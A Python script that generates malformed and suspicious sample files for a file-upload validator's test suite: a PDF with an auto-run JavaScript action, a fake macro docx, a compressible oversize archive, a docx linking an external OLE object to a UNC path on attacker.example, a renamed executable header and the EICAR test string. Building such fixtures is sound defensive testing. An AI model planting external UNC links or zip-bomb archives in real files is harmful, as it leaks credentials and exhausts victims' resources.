"""Build the abnormal sample files (all homemade, fictional; the only virus
sample is the EICAR test string, per the order's constraint).

Samples land in samples/ and are consumed by the pytest suite.
"""
from __future__ import annotations

import io
import json
import zipfile
from pathlib import Path

import pymupdf
from pypdf import PdfReader, PdfWriter

ROOT = Path(__file__).resolve().parent.parent
SAMPLES = ROOT / "samples"
EICAR = (b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")


def _clean_pdf(path: Path) -> None:
    doc = pymupdf.open()
    page = doc.new_page()
    page.insert_text((72, 80), "Service Agreement (fictional)", fontsize=18)
    page.insert_text((72, 120), "Party A and Party B agree on the following fictional terms.",
                     fontsize=10.5)
    for i in range(2, 61):
        doc.new_page().insert_text((72, 80), f"Annex page {i} (fictional filler text).",
                                   fontsize=10.5)
    doc.save(str(path))
    doc.close()


def _encrypted_pdf(path: Path) -> None:
    src = SAMPLES / "_plain_for_enc.pdf"
    _clean_pdf(src)
    reader = PdfReader(str(src))
    writer = PdfWriter()
    writer.append(reader)
    writer.encrypt(user_password="secret", owner_password="owner")
    with open(path, "wb") as fh:
        writer.write(fh)
    src.unlink()


def _pdf_with_js(path: Path) -> None:
    doc = pymupdf.open()
    page = doc.new_page()
    page.insert_text((72, 80), "Contract with embedded open action (fictional)", fontsize=12)
    data = doc.tobytes()
    doc.close()
    # MuPDF writes "/Type/Catalog" (no space) - cover both spellings
    for marker in (b"/Type/Catalog", b"/Type /Catalog"):
        if marker in data:
            inject = (b"/Type/Catalog /OpenAction << /S /JavaScript /JS (app.alert\\('hi'\\)) >>")
            path.write_bytes(data.replace(marker, inject, 1))
            return
    raise AssertionError("no catalog marker found in generated PDF")


def _pdf_61_pages(path: Path) -> None:
    doc = pymupdf.open()
    for i in range(61):
        doc.new_page().insert_text((72, 80), f"Page {i} (fictional).", fontsize=10.5)
    doc.save(str(path))
    doc.close()


def _macro_docx(path: Path) -> None:
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml",
                    '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        zf.writestr("word/document.xml",
                    '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body/></w:document>')
        zf.writestr("word/vbaProject.bin", b"\x00" * 2048)  # fake vba container


def _oversize_archive_docx(path: Path, target_uncompressed: int) -> None:
    """A docx whose *declared* uncompressed content exceeds the 100MB cap.

    The members are highly compressible (zeros), so the file itself stays tiny
    while the uncompressed accounting crosses the limit -> zip bomb signature.
    """
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml",
                    '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        zf.writestr("word/document.xml",
                    '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body/></w:document>')
        # 110 MB of zeros compresses to a few hundred KB
        chunk = b"\x00" * (10 * 1024 * 1024)
        for i in range(11):
            zf.writestr(f"word/media/pad_{i}.bin", chunk)


def _external_ole_docx(path: Path) -> None:
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml",
                    '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        zf.writestr("word/document.xml",
                    '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
                    '<w:body><w:p><w:object><o:OLEObject Type="Embed" ProgID="Word.Document"/>'
                    "</w:object></w:p></w:body></w:document>")
        zf.writestr("word/_rels/document.xml.rels",
                    '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                    '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject"'
                    ' Target="file:///\\\\attacker.example\\share\\ole.bin" TargetMode="External"/></Relationships>')


def _big_image(path: Path, w: int, h: int) -> None:
    from PIL import Image
    img = Image.new("RGB", (w, h), (200, 210, 220))
    img.save(path, format="JPEG", quality=50)


def _small_jpg_with_exif(path: Path) -> None:
    from PIL import Image
    img = Image.new("RGB", (120, 90), (30, 60, 90))
    exif = Image.Exif()
    exif[37510] = "UserComment=fictional-camera-owner"   # 37510 = UserComment
    exif[271] = "FictionalBrand"                          # Make
    exif[272] = "FictionalModel X1"                       # Model
    img.save(path, format="JPEG", exif=exif.tobytes())


def _renamed_exe_as_pdf(path: Path) -> None:
    # a PE executable renamed to .pdf — magic bytes must catch it
    pe = b"MZ\x90\x00\x03" + b"\x00" * 58 + b"\x80\x00\x00\x00" + b"\x00" * 4000
    path.write_bytes(pe)


def _renamed_jpg_as_pdf(path: Path) -> None:
    _small_jpg_with_exif(SAMPLES / "_tmp.jpg")
    data = (SAMPLES / "_tmp.jpg").read_bytes()
    (SAMPLES / "_tmp.jpg").unlink()
    (SAMPLES / "renamed_jpg_as_pdf.pdf").write_bytes(data)


def _renamed_zip_as_docx(path: Path) -> None:
    # a plain zip (not a docx container) renamed to .docx — no word/document.xml
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("readme.txt", "just an archive, not an office document")


def _empty_file(path: Path) -> None:
    path.write_bytes(b"")


def _truncated_pdf(path: Path) -> None:
    _clean_pdf(SAMPLES / "_plain.pdf")
    data = (SAMPLES / "_plain.pdf").read_bytes()
    (SAMPLES / "_plain.pdf").unlink()
    path.write_bytes(data[: len(data) // 3])


def _eicar(path: Path) -> None:
    path.write_bytes(EICAR)


def main() -> None:
    SAMPLES.mkdir(exist_ok=True)
    _clean_pdf(SAMPLES / "clean_60p.pdf")
    _encrypted_pdf(SAMPLES / "encrypted.pdf")
    _pdf_with_js(SAMPLES / "pdf_with_js.pdf")
    _pdf_61_pages(SAMPLES / "too_many_pages_61p.pdf")
    _macro_docx(SAMPLES / "macro_docx.docx")
    _oversize_archive_docx(SAMPLES / "oversize_archive.docx", 110 * 1024 * 1024)
    _external_ole_docx(SAMPLES / "external_ole.docx")
    _big_image(SAMPLES / "oversize_8001x100.jpg", 8001, 100)
    _small_jpg_with_exif(SAMPLES / "photo_with_exif.jpg")
    _renamed_exe_as_pdf(SAMPLES / "renamed_exe_as_pdf.pdf")
    _renamed_jpg_as_pdf(SAMPLES / "renamed_jpg_as_pdf.pdf")
    _empty_file(SAMPLES / "empty.pdf")
    _truncated_pdf(SAMPLES / "truncated.pdf")
    _eicar(SAMPLES / "eicar.txt")
    _renamed_zip_as_docx(SAMPLES / "renamed_zip_as_docx.docx")
    for p in sorted(SAMPLES.iterdir()):
        print(f"{p.name:32s} {p.stat().st_size:>10,d} bytes")


if __name__ == "__main__":
    main()
